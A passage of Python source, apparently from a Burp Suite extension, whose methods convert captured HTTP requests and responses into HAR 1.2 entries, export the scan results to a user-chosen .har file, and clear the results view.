    # -- HAR ----------------------------------------------------------------

    def _build_har_entry(self, started_dt, elapsed_ms, url_str,
                         request_bytes, response_bytes):
        request_info = self._helpers.analyzeRequest(request_bytes)
        request_headers_raw = list(request_info.getHeaders())[1:]
        request_headers = []
        mime_type = 'application/octet-stream'
        for header in request_headers_raw:
            if ':' in header:
                key, value = header.split(':', 1)
                request_headers.append({'name': key.strip(), 'value': value.strip()})
                if key.strip().lower() == 'content-type':
                    mime_type = value.strip()
        query_params = []
        for parameter in request_info.getParameters():
            if parameter.getType() == 0:
                query_params.append({
                    'name': parameter.getName(), 'value': parameter.getValue()})
        request_body_bytes = request_bytes[request_info.getBodyOffset():]
        request_body_str = self._helpers.bytesToString(request_body_bytes)
        har_request = {
            'method': request_info.getMethod(),
            'url': url_str,
            'httpVersion': 'HTTP/1.1',
            'cookies': [],
            'headers': request_headers,
            'queryString': query_params,
            'headersSize': -1,
            'bodySize': len(request_body_bytes),
        }
        if len(request_body_bytes) > 0:
            har_request['postData'] = {'mimeType': mime_type, 'text': request_body_str}

        if response_bytes:
            response_info = self._helpers.analyzeResponse(response_bytes)
            response_headers_raw = list(response_info.getHeaders())
            status_parts = response_headers_raw[0].split(' ', 2)
            status_text = status_parts[2] if len(status_parts) > 2 else ''
            response_headers = []
            response_mime = 'text/plain'
            for header in response_headers_raw[1:]:
                if ':' in header:
                    key, value = header.split(':', 1)
                    response_headers.append({'name': key.strip(), 'value': value.strip()})
                    if key.strip().lower() == 'content-type':
                        response_mime = value.strip()
            response_body_bytes = response_bytes[response_info.getBodyOffset():]
            har_response = {
                'status': int(response_info.getStatusCode()),
                'statusText': status_text,
                'httpVersion': 'HTTP/1.1',
                'cookies': [],
                'headers': response_headers,
                'content': {
                    'size': len(response_body_bytes),
                    'mimeType': response_mime,
                    'text': self._helpers.bytesToString(response_body_bytes),
                },
                'redirectURL': '',
                'headersSize': -1,
                'bodySize': len(response_body_bytes),
            }
        else:
            har_response = {
                'status': 0,
                'statusText': 'No Response',
                'httpVersion': 'HTTP/1.1',
                'cookies': [],
                'headers': [],
                'content': {'size': 0, 'mimeType': 'text/plain', 'text': ''},
                'redirectURL': '',
                'headersSize': -1,
                'bodySize': 0,
            }
        return {
            'startedDateTime': started_dt,
            'time': elapsed_ms,
            'request': har_request,
            'response': har_response,
            'cache': {},
            'timings': {'send': 0, 'wait': elapsed_ms, 'receive': 0},
        }

    def export_har(self, event):
        if self.running:
            JOptionPane.showMessageDialog(self.root, 'Stop the scan first.')
            return
        chooser = JFileChooser()
        if chooser.showSaveDialog(self.root) != JFileChooser.APPROVE_OPTION:
            return
        out_path = chooser.getSelectedFile().getAbsolutePath()
        if not out_path.lower().endswith('.har'):
            out_path += '.har'
        entries = list(self.results)
        clean_entries = []
        for entry in entries:
            clean_entries.append(dict((key, value) for key, value in entry.items()
                                      if not key.startswith('_')))
        har_doc = {
            'log': {
                'version': '1.2',
                'creator': {'name': TOOL_NAME, 'version': VERSION},
                'comment': 'Author: %s | %s' % (AUTHOR, CREDITS),
                'entries': clean_entries,
            }
        }
        try:
            with open(out_path, 'w') as output_file:
                output_file.write(json.dumps(har_doc, indent=2))
        except Exception:
            JOptionPane.showMessageDialog(self.root, 'Could not write HAR file.')

    def clear_results(self, event):
        if self.running:
            JOptionPane.showMessageDialog(self.root, 'Stop the scan first.')
            return
        self.resultsModel.setRowCount(0)
        self.results = []
        self.response_store.clear()
        self._current_service = None
        self._current_request = None
        self._current_response = None
        empty = self._helpers.stringToBytes('')
        self.requestViewer.setMessage(empty, True)
        self.responseViewer.setMessage(empty, False)
        self.update_results_count()
        self.summaryLabel.setText('Ready')
        self.progressBar.setValue(0)
        self.progressBar.setString('0 / 0')
